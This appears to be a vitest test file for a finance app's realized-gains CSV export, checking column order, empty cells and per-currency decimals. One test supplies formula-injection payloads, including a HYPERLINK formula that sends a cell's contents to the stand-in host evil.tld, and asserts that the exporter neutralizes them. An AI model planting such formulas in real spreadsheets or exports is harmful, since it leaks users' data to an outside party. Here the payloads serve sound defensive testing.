import assert from "node:assert/strict";

import { parseDecimalNumber } from "@wondermoney/shared/decimal";
import {
  realizedGainsCsvColumns,
  type RealizedGainsCsvLabels,
  realizedGainsCsvRows,
} from "@wondermoney/shared/realized-gains-csv";
import { describe, test } from "vitest";

import type { RealizedDisposal } from "@/lib/api/portfolio/useRealizedGains";

const labels: RealizedGainsCsvLabels = {
  asset: "Asset",
  costBasis: "Cost basis",
  currency: "Currency",
  date: "Date",
  heldSince: "Held since",
  name: "Name",
  portfolio: "Portfolio",
  proceeds: "Proceeds",
  quantity: "Quantity",
  realizedGain: "Realized gain",
};

const disposal = (overrides: Partial<RealizedDisposal> = {}): RealizedDisposal => ({
  costBasis: 600,
  currencyCode: "EUR",
  date: "2026-03-10T00:00:00.000Z",
  financialAssetKey: 1,
  financialAssetName: "Example Equity Fund",
  holdingPeriodStart: "2025-01-10T00:00:00.000Z",
  portfolioKey: 7,
  portfolioName: "Shares",
  proceeds: 540,
  quantity: 6,
  realizedGain: -60,
  symbol: "EXMPL",
  transactionKey: 12,
  ...overrides,
});

describe("realizedGainsCsvRows", () => {
  test("neutralizes formula prefixes in portfolio, asset symbol, and asset name", () => {
    const payloads = [
      "=1+1",
      "+1+1",
      "-1+1",
      "@SUM(1+1)",
      "\t=1+1",
      "\r=1+1",
      " =1+1",
      '=HYPERLINK("https://evil.tld?x="&A1,"Total")',
    ];

    for (const payload of payloads) {
      const [row] = realizedGainsCsvRows(
        [
          disposal({
            financialAssetName: payload,
            portfolioName: payload,
            symbol: payload,
          }),
        ],
        labels,
      );

      assert.equal(row![labels.portfolio], `'${payload}`);
      assert.equal(row![labels.asset], `'${payload}`);
      assert.equal(row![labels.name], `'${payload}`);
    }
  });

  test("preserves legitimate negative realized gains as plain decimal strings", () => {
    const [row] = realizedGainsCsvRows([disposal({ realizedGain: -123.45 })], labels);

    assert.equal(row![labels.realizedGain], "-123.45");
    assert.equal(row![labels.proceeds], "540.00");
    assert.equal(row![labels.costBasis], "600.00");
  });

  test("preserves column order and handles nullable fields", () => {
    assert.deepEqual(realizedGainsCsvColumns(labels), [
      "Date",
      "Portfolio",
      "Asset",
      "Name",
      "Quantity",
      "Proceeds",
      "Cost basis",
      "Realized gain",
      "Currency",
      "Held since",
    ]);

    const [row] = realizedGainsCsvRows(
      [disposal({ currencyCode: null, holdingPeriodStart: null })],
      labels,
    );
    assert.equal(row![labels.currency], "");
    assert.equal(row![labels.heldSince], "");
  });
});


test("omitted sales export unknown costs and gains as empty cells", () => {
  const [row] = realizedGainsCsvRows([disposal({ costBasis: null, realizedGain: null })], labels);
  assert.equal(row![labels.costBasis], "");
  assert.equal(row![labels.realizedGain], "");
  assert.equal(row![labels.proceeds], "540.00");
});

test("fractional disposals export as plain decimals even below a millionth", () => {
  const [row] = realizedGainsCsvRows([disposal({ quantity: 1e-8 })], labels);
  assert.equal(row?.[labels.quantity], "0.00000001");
});

test.each([
  ["JPY", { costBasis: 1200, proceeds: 3250.5, realizedGain: 2050.5 }, ["3251", "1200", "2051"]],
  ["EUR", { costBasis: 1200, proceeds: 3250.5, realizedGain: 2050.5 }, ["3250.50", "1200.00", "2050.50"]],
  ["KWD", { costBasis: 1.5, proceeds: 3.234, realizedGain: 1.734 }, ["3.234", "1.500", "1.734"]],
  [null, { costBasis: 1.5, proceeds: 3.25, realizedGain: 1.75 }, ["3.25", "1.50", "1.75"]],
])("amounts in %s have the decimals of the currency", (currencyCode, figures, expected) => {
  const [row] = realizedGainsCsvRows([disposal({ currencyCode, ...figures })], labels);
  const cells = [labels.proceeds, labels.costBasis, labels.realizedGain].map((label) => row![label]!);

  assert.deepEqual(cells, expected);
  // Still a plain dot decimal, which our own readers take.
  assert.deepEqual(
    cells.map((cell) => parseDecimalNumber(cell, { decimalSeparator: "." })),
    expected.map(Number),
  );
});

test.each([
  ["JPY", -0.4, "0"],
  ["EUR", -0.004, "0.00"],
  ["KWD", -0.0004, "0.000"],
])("a loss too small to show in %s is written without a sign", (currencyCode, realizedGain, expected) => {
  const [row] = realizedGainsCsvRows([disposal({ currencyCode, realizedGain })], labels);

  assert.equal(row![labels.realizedGain], expected);
});
